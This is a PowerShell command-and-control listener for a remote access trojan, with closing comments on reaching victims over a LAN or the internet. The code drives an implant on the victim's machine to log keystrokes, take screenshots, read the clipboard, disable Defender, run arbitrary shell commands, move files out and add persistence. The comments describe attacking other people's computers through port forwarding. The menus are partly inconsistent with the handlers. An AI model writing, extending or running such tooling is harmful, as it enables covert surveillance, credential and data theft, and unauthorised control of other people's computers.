# FINAL WORKING listener.ps1

# ==================== CONFIG ====================
$ServerPort = 4444
$LogFile = "Session.log"

# ==================== DISPLAY ====================
function Show-Banner {
    Clear-Host
    Write-Host @"
    
▓█████▄  ▒█████   ███▄    █   ▄████ 
▒██▀ ██▌▒██▒  ██▒ ██ ▀█   █  ██▒ ▀█▒
░██   █▌▒██░  ██▒▓██  ▀█ ██▒▒██░▄▄▄░
░▓█▄   ▌▒██   ██░▓██▒  ▐▌██▒░▓█  ██▓
░▒████▓ ░ ████▓▒░▒██░   ▓██░░▒▓███▀▒
 ▒▒▓  ▒ ░ ▒░▒░▒░ ░ ▒░   ▒ ▒  ░▒   ▒ 
 ░ ▒  ▒   ░ ▒ ▒░ ░ ░░   ░ ▒░  ░   ░ 
 ░ ░  ░ ░ ░ ░ ▒     ░   ░ ░ ░ ░   ░ 
   ░        ░ ░           ░       ░ 
 ░                                   

        CONTROL CENTER v4.0
          FINAL WORKING VERSION
"@ -ForegroundColor Cyan
    
    Write-Host "=" * 60 -ForegroundColor Cyan
}

function Show-Menu {
    Write-Host @"

[ 1. SYSTEM INFO ]        [ 6. FILE OPERATIONS ]
   ├── Get System Info       ├── Upload File to Target
   ├── Get Process List      ├── Download File from Target
   ├── Get WiFi Passwords    └── List Directory
   └── Check Admin Status

[ 2. SURVEILLANCE ]       [ 7. REMOTE CONTROL ]
   ├── Take Screenshot       ├── Execute Command
   ├── Start Keylogger       ├── PowerShell
   └── Get Keystrokes        └── Show Message Box

[ 3. SYSTEM CONTROL ]     [ 8. PERSISTENCE ]
   ├── Disable Defender      ├── Add Persistence
   ├── Lock Workstation      ├── Remove Persistence
   └── Get Clipboard         └── Uninstall

[ 4. SESSION ]
   ├── Disconnect
   └── Exit

"@ -ForegroundColor Gray
}

# ==================== NETWORK FUNCTIONS ====================
function Start-Listener {
    Write-Host "[+] Starting listener on port $ServerPort..." -ForegroundColor Green
    
    # Clear port if in use
    $conflict = Get-NetTCPConnection -LocalPort $ServerPort -ErrorAction SilentlyContinue
    if ($conflict) {
        Stop-Process -Id $conflict.OwningProcess -Force -ErrorAction SilentlyContinue
        Start-Sleep 1
    }
    
    try {
        $endpoint = New-Object System.Net.IPEndPoint ([System.Net.IPAddress]::Any, $ServerPort)
        $listener = New-Object System.Net.Sockets.TcpListener $endpoint
        $listener.Start()
        
        Write-Host "[+] Listener started successfully!" -ForegroundColor Green
        return $listener
    }
    catch {
        Write-Host "[!] Failed to start listener: $_" -ForegroundColor Red
        return $null
    }
}

function Send-Command {
    param([string]$Command)
    try {
        $script:writer.WriteLine($Command)
    }
    catch {
        $script:connected = $false
        Write-Host "[!] Failed to send command" -ForegroundColor Red
    }
}

function Read-Response {
    $response = @()
    try {
        while ($true) {
            $line = $script:reader.ReadLine()
            if ($line -eq $null) {
                $script:connected = $false
                break
            }
            if ($line -eq "END") { break }
            $response += $line
        }
        return $response
    }
    catch {
        $script:connected = $false
        return @("[Connection lost]")
    }
}

# ==================== FILE FUNCTIONS ====================
function Upload-File {
    param([string]$LocalPath)
    
    if (!(Test-Path $LocalPath)) {
        Write-Host "[!] File not found: $LocalPath" -ForegroundColor Red
        return
    }
    
    try {
        $bytes = [System.IO.File]::ReadAllBytes($LocalPath)
        $base64 = [Convert]::ToBase64String($bytes)
        $fileName = Split-Path $LocalPath -Leaf
        
        Write-Host "[+] Uploading $fileName ($($bytes.Length) bytes)..." -ForegroundColor Yellow
        Send-Command "CMD:DOWNLOAD|$LocalPath"
        Start-Sleep 1
        
        # Actually we'll handle download differently - file download is already implemented in client
        # For upload, we need to send as base64
        Send-Command "FILE_UPLOAD:$fileName|$base64"
        
        $response = Read-Response
        $response | ForEach-Object { Write-Host $_ -ForegroundColor Gray }
    }
    catch {
        Write-Host "[!] Upload failed: $_" -ForegroundColor Red
    }
}

function Download-File {
    param([string]$RemotePath)
    
    Write-Host "[+] Requesting file: $RemotePath" -ForegroundColor Yellow
    Send-Command "CMD:DOWNLOAD|$RemotePath"
    
    $response = Read-Response
    if ($response[0] -match "FILE_START\|(.+?)\|(\d+)") {
        $fileName = $matches[1]
        $fileSize = $matches[2]
        
        Write-Host "[+] Receiving file: $fileName ($fileSize bytes)" -ForegroundColor Green
        
        # Read the file data (it's sent after the FILE_START line)
        $fileData = ""
        while ($true) {
            $line = $script:reader.ReadLine()
            if ($line -eq "FILE_END") { break }
            if ($line -eq $null) { break }
            $fileData += $line
        }
        
        # Save file
        $savePath = Join-Path (Get-Location) $fileName
        $bytes = [Convert]::FromBase64String($fileData)
        [System.IO.File]::WriteAllBytes($savePath, $bytes)
        
        Write-Host "[+] File saved: $savePath" -ForegroundColor Green
    }
    else {
        $response | ForEach-Object { Write-Host $_ -ForegroundColor Red }
    }
}

# ==================== MAIN LOOP ====================
function Main-Loop {
    $listener = Start-Listener
    if ($listener -eq $null) { return }
    
    while ($true) {
        Show-Banner
        Write-Host "[+] Waiting for connection..." -ForegroundColor Yellow
        
        try {
            $client = $listener.AcceptTcpClient()
            $stream = $client.GetStream()
            $script:reader = New-Object System.IO.StreamReader $stream
            $script:writer = New-Object System.IO.StreamWriter $stream
            $script:writer.AutoFlush = $true
            $script:connected = $true
            
            Write-Host "[+] Client connected!" -ForegroundColor Green
            [console]::Beep(1000, 300)
            
            # Read handshake
            $handshake = $script:reader.ReadLine()
            if ($handshake -match "HELLO\|(.*?)\|(.*?)\|(.*?)\|(.*)") {
                $user = $matches[1]
                $pc = $matches[2]
                $os = $matches[3]
                $admin = $matches[4]
                
                Write-Host "[TARGET] $user@$pc" -ForegroundColor Cyan
                Write-Host "[OS] $os" -ForegroundColor Gray
                Write-Host "[ADMIN] $admin" -ForegroundColor $(if ($admin -eq "True") { "Red" } else { "Gray" })
            }
            
            # Command loop
            while ($script:connected) {
                Show-Banner
                Write-Host "[CONNECTED] $user@$pc" -ForegroundColor Green
                Write-Host "=" * 60 -ForegroundColor Cyan
                Show-Menu
                
                Write-Host "`nTest> " -NoNewline -ForegroundColor Green
                $choice = Read-Host
                
                switch ($choice) {
                    "1" {
                        Send-Command "CMD:SYSINFO"
                        $response = Read-Response
                        $response | ForEach-Object { Write-Host $_ -ForegroundColor White }
                        Pause
                    }
                    
                    "2" {
                        Write-Host @"
[1] Take Screenshot
[2] Get Keystrokes
[3] Clear Keylog
"@ -ForegroundColor Gray
                        $sub = Read-Host "Select"
                        switch ($sub) {
                            "1" {
                                Send-Command "CMD:SCREENSHOT"
                                $response = Read-Response
                                if ($response[0] -match "SCREENSHOT\|(.+)") {
                                    $base64 = $matches[1]
                                    $bytes = [Convert]::FromBase64String($base64)
                                    $fileName = "screenshot_$(Get-Date -Format 'HHmmss').jpg"
                                    [System.IO.File]::WriteAllBytes($fileName, $bytes)
                                    Write-Host "[+] Screenshot saved: $fileName" -ForegroundColor Green
                                    # Try to open it
                                    try { Start-Process $fileName } catch {}
                                }
                                else {
                                    $response | ForEach-Object { Write-Host $_ -ForegroundColor Red }
                                }
                                Pause
                            }
                            "2" {
                                Send-Command "CMD:KEYLOG"
                                $response = Read-Response
                                if ($response.Count -eq 0 -or $response[0] -eq "") {
                                    Write-Host "[!] No keystrokes recorded" -ForegroundColor Yellow
                                }
                                else {
                                    $response | ForEach-Object { Write-Host $_ -ForegroundColor Magenta }
                                }
                                Pause
                            }
                            "3" {
                                Send-Command "CMD:KEYLOG"
                                $null = Read-Response
                                Write-Host "[+] Keylog cleared" -ForegroundColor Green
                            }
                        }
                    }
                    
                    "3" {
                        Write-Host @"
[1] Disable Defender (Admin)
[2] Lock Workstation
[3] Get Clipboard
"@ -ForegroundColor Gray
                        $sub = Read-Host "Select"
                        switch ($sub) {
                            "1" {
                                Send-Command "CMD:DISABLE_DEFENDER"
                                $response = Read-Response
                                $response | ForEach-Object { Write-Host $_ -ForegroundColor $(if ($_ -like "*DISABLED*") { "Green" } else { "Red" }) }
                                Pause
                            }
                            "2" {
                                Send-Command "CMD:LOCK"
                                Write-Host "[+] Workstation lock command sent" -ForegroundColor Yellow
                            }
                            "3" {
                                Send-Command "CMD:GET_CLIPBOARD"
                                $response = Read-Response
                                Write-Host "[CLIPBOARD]" -ForegroundColor Cyan
                                $response | ForEach-Object { Write-Host "  $_" -ForegroundColor White }
                                Pause
                            }
                        }
                    }
                    
                    "4" {
                        $confirm = Read-Host "Disconnect from target? (y/n)"
                        if ($confirm -eq "y") {
                            $client.Close()
                            $script:connected = $false
                            Write-Host "[+] Disconnected" -ForegroundColor Yellow
                            Start-Sleep 2
                        }
                    }
                    
                    "5" {
                        Write-Host @"
[1] Get Process List
[2] Kill Process
"@ -ForegroundColor Gray
                        $sub = Read-Host "Select"
                        switch ($sub) {
                            "1" {
                                Send-Command "CMD:PROCESS_LIST"
                                $response = Read-Response
                                $response | ForEach-Object { Write-Host $_ -ForegroundColor White }
                                Pause
                            }
                            "2" {
                                $proc = Read-Host "Process name to kill"
                                Send-Command "CMD:PROCESS_KILL|$proc"
                                $response = Read-Response
                                $response | ForEach-Object { Write-Host $_ -ForegroundColor $(if ($_ -like "*Killed*") { "Green" } else { "Red" }) }
                                Pause
                            }
                        }
                    }
                    
                    "6" {
                        Write-Host @"
[1] Upload File to Target
[2] Download File from Target
[3] List Directory
"@ -ForegroundColor Gray
                        $sub = Read-Host "Select"
                        switch ($sub) {
                            "1" {
                                $file = Read-Host "Local file path to upload"
                                Upload-File $file
                                Pause
                            }
                            "2" {
                                $file = Read-Host "Remote file path to download"
                                Download-File $file
                                Pause
                            }
                            "3" {
                                $dir = Read-Host "Directory path (e.g., C:\)"
                                Send-Command "CMD:DIR|$dir"
                                $response = Read-Response
                                $response | ForEach-Object { Write-Host $_ -ForegroundColor White }
                                Pause
                            }
                        }
                    }
                    
                    "7" {
                        Write-Host @"
[1] Execute Command
[2] PowerShell
[3] Show Message Box
"@ -ForegroundColor Gray
                        $sub = Read-Host "Select"
                        switch ($sub) {
                            "1" {
                                $cmd = Read-Host "Command to execute"
                                Send-Command "CMD:SHELL|$cmd"
                                $response = Read-Response
                                $response | ForEach-Object { Write-Host $_ -ForegroundColor White }
                                Pause
                            }
                            "2" {
                                Write-Host "Enter PowerShell commands (type 'exit' to return):" -ForegroundColor Yellow
                                while ($true) {
                                    $ps = Read-Host "PS>"
                                    if ($ps -eq "exit") { break }
                                    Send-Command $ps
                                    $response = Read-Response
                                    $response | ForEach-Object { Write-Host $_ }
                                }
                            }
                            "3" {
                                $msg = Read-Host "Message to show"
                                Send-Command "CMD:MSG|$msg"
                                Write-Host "[+] Message box sent" -ForegroundColor Green
                            }
                        }
                    }
                    
                    "8" {
                        Write-Host @"
[1] Add Persistence
[2] Remove Persistence
[3] Uninstall
"@ -ForegroundColor Gray
                        $sub = Read-Host "Select"
                        switch ($sub) {
                            "1" {
                                Send-Command "CMD:PERSISTENCE_ADD"
                                $response = Read-Response
                                $response | ForEach-Object { Write-Host $_ -ForegroundColor $(if ($_ -eq "ADDED") { "Green" } else { "Red" }) }
                                Pause
                            }
                            "2" {
                                Send-Command "CMD:PERSISTENCE_REMOVE"
                                $response = Read-Response
                                $response | ForEach-Object { Write-Host $_ -ForegroundColor $(if ($_ -eq "REMOVED") { "Green" } else { "Red" }) }
                                Pause
                            }
                            "3" {
                                $confirm = Read-Host "WARNING: This will remove the implant! Type 'YES' to confirm"
                                if ($confirm -eq "YES") {
                                    Send-Command "CMD:UNINSTALL"
                                    Write-Host "[+] Uninstall command sent" -ForegroundColor Red
                                    Start-Sleep 2
                                }
                            }
                        }
                    }
                    
                    "exit" {
                        $client.Close()
                        $listener.Stop()
                        Write-Host "[+] Goodbye!" -ForegroundColor Green
                        exit
                    }
                    
                    default {
                        if ($choice -ne "") {
                            Write-Host "[!] Invalid option" -ForegroundColor Red
                            Start-Sleep 1
                        }
                    }
                }
                
                # Check connection
                if (!$client.Connected) {
                    $script:connected = $false
                    Write-Host "[!] Connection lost" -ForegroundColor Red
                    Start-Sleep 2
                }
            }
        }
        catch {
            Write-Host "[!] Connection error: $_" -ForegroundColor Red
            Start-Sleep 5
        }
    }
}

# ==================== ENTRY POINT ====================
try {
    # Set window title
    $Host.UI.RawUI.WindowTitle = " Control Center - Port $ServerPort"
    
    # Start
    Show-Banner
    Write-Host "[+] Initializing Control Center..." -ForegroundColor Green
    
    # Open firewall port
    try {
        New-NetFirewallRule -DisplayName "Port" -Direction Inbound -Protocol TCP -LocalPort $ServerPort -Action Allow -ErrorAction SilentlyContinue
    } catch {}
    
    Main-Loop
}
catch {
    Write-Host "[!] Fatal error: $_" -ForegroundColor Red
    Pause
}





# 1. TARGET: A Real Computer on the Same Wi-Fi/LAN
# Scenario: You are attacking another laptop, PC, or phone connected to the same router as you.
# Interface to Look For: Wireless LAN adapter Wi-Fi OR Ethernet adapter Ethernet (if plugged in).
# Your IP to Use: 192.168.93.36 (from your current log)
# Why: This is your address on the local network. The target machine can "see" this IP through the router.
# 2. TARGET: A Virtual Machine (VMware/VirtualBox) set to "Bridged"
# Scenario: Your target is a VM, but you set its network adapter to "Bridged Adapter".
# Interface to Look For: Same as above (Wi-Fi or Ethernet).
# Your IP to Use: 192.168.93.36
# Why: "Bridged" makes the VM act like a real device on your Wi-Fi. It talks to your main IP just like a separate laptop would.
# 3. TARGET: A Virtual Machine set to "Host-Only"
# Scenario: You are testing safely on a VM that has no internet, only a connection to your host PC.
# Interface to Look For: Ethernet adapter Ethernet 3 (or similar VirtualBox/VMware adapter).
# Your IP to Use: 192.168.56.1
# Why: This is a private network just between your PC and the VM. Your Wi-Fi IP won't work here; you must use the specific adapter created by the virtualization software.
# 4. TARGET: A Computer Over the Internet (WAN)
# Scenario: The target is miles away, not on your Wi-Fi.
# Interface to Look For: None in ipconfig. You need your Public IP.
# Your IP to Use: Google "what is my ip".
# Requirement: You MUST port forward port 4444 on your router to your local IP (192.168.93.36) for this to work.
# Summary Cheat Sheet:
# Local Network / Bridged VM: Use 192.168.93.36 (Wi-Fi IP)
# Host-Only VM: Use 192.168.56.1 (Virtual Adapter IP)
# Internet: Use Public IP (requires Port Forwarding)
